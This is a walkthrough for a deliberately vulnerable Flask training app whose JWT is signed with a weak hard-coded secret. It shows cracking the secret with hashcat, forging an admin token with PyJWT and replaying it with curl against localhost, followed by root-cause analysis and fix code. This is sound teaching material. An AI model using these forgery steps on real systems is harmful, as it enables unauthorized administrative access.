# Trust Me Pls — Walkthrough

| | |
|---|---|
| **Vulnerability** | Weak JWT signing secret / token forgery |
| **App** | [`vuln-apps/trust-me-pls/app/`](../app/) |
| **Stack** | Python, Flask, PyJWT, Gunicorn, Docker |

## Running locally

```bash
cd vuln-apps/trust-me-pls/app
docker build -t ivwa-trust-me-pls .
docker run --rm -p 127.0.0.1:10007:10000 -e FLAG='IVWA{demo}' ivwa-trust-me-pls
```

Open <http://localhost:10007>.

## The vulnerability

After login, the server issues an HS256 JWT in a cookie named `token`. The token contains an identity and an authorization claim:

```json
{
  "user": "alice",
  "role": "user",
  "iat": 1763930000
}
```

The `/admin` route trusts the `role` claim after decoding the token. The token is correctly signed and the app rejects forged signatures, so editing the payload alone does not work. The weakness is the key used to create the signature: it is a single common word, `letmein`, and it is hard-coded in the application.

Because HS256 is symmetric, anyone who learns the secret can create a valid signature for any payload. A JWT signature only proves that the signer knew the key; it does not make a weak key strong.

## Exploit steps

1. Open <http://localhost:10007> and sign in with the staff account shown on the login page: `alice` / `alice`.
2. Inspect the `token` cookie. Its header uses `HS256`, and its payload contains `"role": "user"`.
3. Recover the signing secret offline with a dictionary attack. Save the token to a file and use hashcat's JWT mode:

   ```bash
   hashcat -m 16500 token.txt /usr/share/wordlists/rockyou.txt
   ```

   The secret is `letmein`.

4. Forge a token with the role changed to `admin`:

   ```python
   import jwt

   forged = jwt.encode(
       {"user": "alice", "role": "admin", "iat": 1763930000},
       "letmein",
       algorithm="HS256",
   )
   print(forged)
   ```

5. Replace the `token` cookie with the forged value and request `/admin`:

   ```bash
   curl -b "token=$FORGED" http://localhost:10007/admin
   ```

The admin area now renders the flag.

## Root cause

Several decisions combine into a full authentication bypass:

- The HMAC secret comes from a small, guessable password space and is committed to source.
- Authorization depends entirely on a client-held claim (`role`) with no server-side lookup or revocation check.
- Tokens have no expiry or audience restriction, and there is no key rotation plan.
- Only HS256 is accepted, so the `alg: none` shortcut is blocked, but the weak key still makes token forgery practical.

Offline guessing is not visible to the server, so rate-limiting the login endpoint would not stop this attack.

## How to fix it

Use a high-entropy secret, load it from the environment, and refuse to start with a missing or weak key. Verify only the intended algorithms and validate claims:

```python
import os
import jwt
from flask import request

JWT_SECRET = os.environ["JWT_SECRET"]
if len(JWT_SECRET) < 32:
    raise RuntimeError("JWT_SECRET must be at least 32 high-entropy characters")

def read_token():
    token = request.cookies.get("token", "")
    try:
        return jwt.decode(
            token,
            JWT_SECRET,
            algorithms=["HS256"],
            options={"require": ["exp", "iat", "sub"]},
        )
    except jwt.PyJWTError:
        return None
```

Generate the secret with a cryptographically secure random source and keep it out of version control:

```bash
python -c 'import secrets; print(secrets.token_urlsafe(48))'
```

Additional hardening:

- Do not store authorization roles in a long-lived token that cannot be revoked. Look up the user's current role from the database using a stable subject (`sub`) on each request.
- Give tokens a short lifetime, include `exp`, `iat`, `iss`, and `aud`, and validate all of them. Rotate signing keys and support revocation for sensitive actions.
- Set cookies with `HttpOnly`, `Secure`, and an appropriate `SameSite` value.
- If a signing key is ever committed or suspected leaked, rotate it immediately; every previously issued token becomes invalid.
- For most applications, a server-side session or an external identity provider is simpler and safer than hand-rolled JWT issuance.

## Design notes

- There is no admin login account. The forged token is the only route to the admin area.
- The app accepts only `HS256`, so `alg: none` does not work.
- The flag is written to `/flag.txt` from the `FLAG` environment variable at container start and is not part of the image or this repository.
- Documentation sits outside `app/`, so the Docker build context does not include this walkthrough.
